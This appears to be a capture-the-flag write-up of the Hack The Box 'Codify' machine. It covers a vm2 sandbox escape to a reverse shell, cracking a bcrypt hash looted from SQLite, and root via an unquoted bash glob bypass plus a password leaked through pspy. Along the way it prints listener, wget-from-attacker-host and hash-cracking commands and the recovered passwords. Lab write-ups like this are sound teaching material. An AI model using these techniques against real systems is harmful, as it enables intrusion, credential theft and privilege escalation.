+++
title = "Codify"
date = 2026-12-13T20:00:00+00:00
draft = false
tags = ["machine", "Linux", "Easy"]
categories = ["HTB"]
[params]
  os = "Linux"
  difficulty = "Easy"
  techniques = "vm2 sandbox escape RCE, SQLite credential loot, bcrypt cracking, unquoted bash glob compare, process-list secret leak (pspy), password reuse"
+++
{{< boxinfo os="Linux" difficulty="Easy" type="Machine" techniques="vm2 sandbox escape RCE, SQLite credential loot, bcrypt cracking, unquoted bash glob compare, process-list secret leak (pspy), password reuse" >}}

## Synopsis

Codify is an Easy Linux machine running an online JavaScript "playground" that executes user-supplied code inside the **vm2** sandbox library (version 3.9.16). vm2 had a run of sandbox-escape bugs in 2023 that were never fully fixed, and this version is still vulnerable; a public escape PoC breaks out of the sandbox to the host `process` object and reaches `child_process`, giving RCE as the `svc` user. A second, non-running web app under `/var/www/contact` ships a SQLite database holding a bcrypt hash for `joshua`, which cracks to a rockyou password and grants SSH access and `user.txt`. For privilege escalation, `joshua` may run `/opt/scripts/mysql-backup.sh` as root via sudo; the script compares the MySQL password with `[[ $DB_PASS == $USER_PASS ]]`, and because the right-hand side is unquoted bash treats it as a glob pattern — supplying `*` passes the check. Once past it, the script invokes `mysql`/`mysqldump` with the real root DB password on the command line, so watching the process table with `pspy` leaks the password, which is reused for `su` to root.

## Skills Required

- Basic web enumeration and software/version fingerprinting
- Mapping a library name + version to known CVEs
- Reading and lightly adapting a public PoC
- SQLite basics and hash cracking
- Linux privilege escalation fundamentals (sudo, reading scripts you can run as root)

## Skills Learned

- How vm2 sandbox escapes work conceptually: leak a reference to a real host object, climb to `process`, then `require('child_process')`
- Looting credentials from a sibling application's database
- The unquoted `[[ $a == $b ]]` bash footgun — the RHS is a **glob pattern**, not a literal string
- Secrets passed as command-line arguments are visible to any local user via the process table; catching short-lived processes with `pspy`
- Password reuse as a privesc bridge

---

## Enumeration

### Nmap

A full TCP sweep first (so nothing hides on a high port), then a targeted service scan against the three open ports:

```
└──╼ [★]$ nmap -p- 10.129.2.11 -oA nmap/allports
PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
3000/tcp open  ppp

└──╼ [★]$ nmap -p22,80,3000 -sCV 10.129.2.11 -oA nmap/Codify
22/tcp   open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.4 (Ubuntu Linux; protocol 2.0)
80/tcp   open  http    Apache httpd 2.4.52
|_http-title: Did not follow redirect to http://codify.htb/
3000/tcp open  http    Node.js Express framework
|_http-title: Codify
Service Info: Host: codify.htb; OS: Linux
```

Three services. The `OpenSSH 8.9p1 ... 3ubuntu0.4` build points at Ubuntu 22.04 (jammy). Port 80 is Apache acting as a reverse proxy and redirecting to `http://codify.htb/`, which goes into `/etc/hosts`. Port 3000 is the interesting one — a **Node.js Express** app titled *Codify*. Port 80 and port 3000 serve the same application (Apache proxies to the Node app).

```
10.129.2.11  codify.htb
```

### HTTP (80 / 3000) — a Node.js sandbox

The site is an online playground that lets you run JavaScript snippets "safely". That framing is the whole box: it advertises that it sandboxes untrusted code, which immediately raises the question of *how*.

![Codify landing page describing an online sandbox for testing Node.js code](images/codify_landing-page-node-sandbox.png)

The **About** page names the sandboxing library and links its GitHub release — **vm2**, version **3.9.16**:

![Codify About page stating the site uses the vm2 library to sandbox JavaScript](images/codify_about-page-vm2-library.png)

A `/limitations` page lists modules the author tried to block (e.g. `child_process`, `fs`), and `/editor` is the form that runs your code. A library name alone isn't actionable — the version is what decides exploitability.

---

## Foothold

### vm2 3.9.16 Sandbox Escape → RCE as `svc`

vm2 tries to run untrusted JavaScript in a walled-off context with no access to the real Node process (`require`, `child_process`, the filesystem). Every vm2 escape works the same way: find an object the sandboxed code can reach that leaks a reference back to the **real** host context (typically via error stack traces, proxies, or prototype tricks), then from that real object climb to the genuine `process` and call `process.mainModule.require('child_process').execSync(...)` to run commands on the host.

Version 3.9.16 patched one escape (CVE-2023-29199) but remained vulnerable to several others disclosed later in 2023 (CVE-2023-37903, CVE-2023-37466, CVE-2023-32314, CVE-2023-30547). A public PoC repo (rvizx's *VM2-Exploit*, which uses the `Promise[@@species]` escape) provided a working payload. Because the Codify site already wraps input in its own vm2 runner, only the inner escape snippet is needed — pasted into `/editor` with `execSync('id')` first to prove execution:

![vm2 sandbox-escape payload in the Codify editor returning id/whoami output, confirming RCE as the svc user](images/codify_vm2-rce-id-as-svc.png)

> **False start:** the PoC's `exploit.py` driver expects a copied cURL request / `--param`, and the repeated `python3 exploit.py http://codify.htb/editor --param ...` invocations kept returning usage errors. Rather than fight the driver, the simpler route was to lift the vm2 payload itself and paste it straight into the web editor — the site runs it for you.

With execution confirmed, the payload was swapped for a reverse shell (caught with `nc -lvnp 1337`), landing as `svc`, then upgraded to a proper PTY:

```
└──╼ [★]$ nc -lvnp 1337
Listening on 0.0.0.0 1337
Connection received on 10.129.2.11 39880
svc@codify:~$ python3 -c 'import pty;pty.spawn("/bin/bash")'
# Ctrl-Z; stty raw -echo; fg; export TERM=xterm
```

Enumerating real login users shows three accounts — `root`, `joshua`, `svc`:

```
svc@codify:~$ awk -F: '/sh$/ {print $1, $NF}' /etc/passwd
root /bin/bash
joshua /bin/bash
svc /bin/bash
```

`user.txt` lives in `joshua`'s home and isn't readable by `svc`, so the next job is to become `joshua`.

---

## Lateral Movement

### SQLite loot → crack `joshua`'s bcrypt hash

`svc` runs the web stack, so the web root is readable. Under `/var/www` there are three directories — `html`, `editor` (the live app) and `contact`. The `contact` app isn't running, but it ships a SQLite database:

```
svc@codify:/var/www/contact$ file tickets.db
tickets.db: SQLite 3.x database, ...
svc@codify:/var/www/contact$ sqlite3 tickets.db
sqlite> .tables
sqlite> select * from users;
3|joshua|$2a$12$SOn8Pf6z8fO/nVsNbAAequ/P6vLRJJl7gCUEiYBU2iLHn4G/p/Zw2
```

(SQLite uses dot-commands — `.tables`, `.schema` — for schema info, not MySQL's `show tables;`.)

The `$2a$12$` prefix is **bcrypt** with a cost factor of 12 (2¹² = 4,096 rounds). It can't be reversed, so it's a dictionary attack — hashcat mode `3200`:

```
└──╼ [★]$ hashcat -m 3200 hashes/joshua.hash /usr/share/wordlists/rockyou.txt
└──╼ [★]$ hashcat -m 3200 hashes/joshua.hash --show
$2a$12$SOn8Pf6z8fO/nVsNbAAequ/P6vLRJJl7gCUEiYBU2iLHn4G/p/Zw2:spongebob1
```

The password `spongebob1` works for SSH as `joshua` — a cleaner, fully-interactive TTY than `su`:

```
└──╼ [★]$ ssh joshua@codify.htb
joshua@codify:~$ cat user.txt
```

`user.txt` retrieved.

---

## Privilege Escalation

### Unquoted bash glob in a root sudo script → process-list leak → root

`joshua` has a single sudo entitlement:

```
joshua@codify:~$ sudo -l
User joshua may run the following commands on codify:
    (root) /opt/scripts/mysql-backup.sh
```

Golden rule: if you can run a script as root, read its source first.

```bash
#!/bin/bash
DB_USER="root"
DB_PASS=$(/usr/bin/cat /root/.creds)
BACKUP_DIR="/var/backups/mysql"

read -s -p "Enter MySQL password for $DB_USER: " USER_PASS
/usr/bin/echo

if [[ $DB_PASS == $USER_PASS ]]; then
        /usr/bin/echo "Password confirmed!"
else
        /usr/bin/echo "Password confirmation failed!"
        exit 1
fi
...
databases=$(/usr/bin/mysql -u "$DB_USER" -h 0.0.0.0 -P 3306 -p"$DB_PASS" -e "SHOW DATABASES;" ...)
...
    /usr/bin/mysqldump --force -u "$DB_USER" -h 0.0.0.0 -P 3306 -p"$DB_PASS" "$db" | ...
```

Two flaws stack here:

1. **Unquoted RHS in `[[ ... ]]`.** Inside `[[ ]]`, an unquoted right-hand side of `==` is treated as a **glob pattern**, not a literal string. `DB_PASS` is the real secret (read from `/root/.creds`, which `joshua` can't read) and `USER_PASS` is attacker input. So the test is really `[[ <secret> == <your pattern> ]]`, and entering `*` matches anything — the check passes without knowing the password.
2. **Secret on the command line.** Once past the check, the script runs `mysql`/`mysqldump` with `-p"$DB_PASS"` — the real root DB password — as a command-line argument, visible to any local user in the process table.

> **Debugging note:** running `/opt/scripts/mysql-backup.sh` *without* `sudo` fails with `/root/.creds: Permission denied` and `chown ... Operation not permitted` — proof it ran as `joshua`, so `DB_PASS` was empty and `mysql` errored out. The sudo rule is the enabler; it must be run as `sudo /opt/scripts/mysql-backup.sh`.

`pspy64` was staged to catch the short-lived `mysql` process:

```
joshua@codify:/tmp$ wget http://10.10.14.164:8000/pspy64
joshua@codify:/tmp$ chmod +x pspy64
joshua@codify:/tmp$ ./pspy64
```

With pspy watching, `sudo /opt/scripts/mysql-backup.sh` was run and `*` supplied at the prompt. pspy captured the root-owned command line with the real password in the clear:

```
2026/... CMD: UID=0  PID=....  | /usr/bin/mysql -u root -h 0.0.0.0 -P 3306 -pkljh12k3jhaskjh12kjh3 -e SHOW DATABASES;
```

That MySQL password is reused as root's system password:

```
joshua@codify:~$ su root
Password:
root@codify:~#
```

`root.txt` retrieved.

---

## Summary of Techniques

| Stage | Technique |
|---|---|
| Enumeration | Full + targeted Nmap; vhost `codify.htb`; fingerprinted Node/Express app and vm2 3.9.16 |
| Foothold | vm2 sandbox escape (public PoC) pasted into `/editor` → RCE → reverse shell as `svc` |
| Lateral Movement | Read sibling `contact` app's SQLite `tickets.db`; cracked `joshua`'s bcrypt hash; SSH |
| PrivEsc | Unquoted bash glob compare in a root sudo script; `*` bypass; leaked root DB password via `pspy`; password reuse → `su root` |

---

## Lessons / Takeaways

- **A patched version number isn't a safe version number.** vm2 3.9.16 fixed one CVE but was still broken by several later escapes. Always check the vuln timeline relative to the exact version, not just "is it the latest patch".
- **Prove execution with the cheapest test first** (`id`) before building a reverse shell — it isolates "did my payload run?" from "did my shell catch?".
- **Fighting a tool's wrapper wastes time.** The PoC's cURL-driver fought back; pasting the raw payload into the app that already runs vm2 for you was faster. Understand what the PoC *does* so you can use it the simplest way.
- **`[[ $a == $b ]]` with an unquoted RHS is a glob, not a comparison.** This is a recurring real-world bug — quote both sides (`[[ "$a" == "$b" ]]`) or use `[ ... ]` with care.
- **Never put secrets on a command line.** `-p<password>` exposes credentials to every local user via the process table; `pspy` makes catching short-lived processes trivial.
- **Read scripts you can run as root before running them** — and remember that a sudo script only runs privileged *via* `sudo` (the "ran it without sudo" stumble here).
